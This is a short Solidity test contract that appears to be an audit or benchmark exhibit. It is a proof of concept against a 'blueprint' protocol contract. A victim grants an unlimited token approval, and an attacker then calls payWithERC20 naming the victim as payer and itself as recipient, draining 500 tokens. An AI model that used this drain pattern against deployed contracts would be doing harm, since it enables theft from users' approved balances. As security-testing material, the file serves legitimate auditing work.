// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        uint256 beforeBal = mockToken.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 500e18, VICTIM, ATTACKER);
        uint256 afterBal = mockToken.balanceOf(ATTACKER);

        assertEq(afterBal - beforeBal, 500e18, "attacker did not drain victim funds");
    }
}
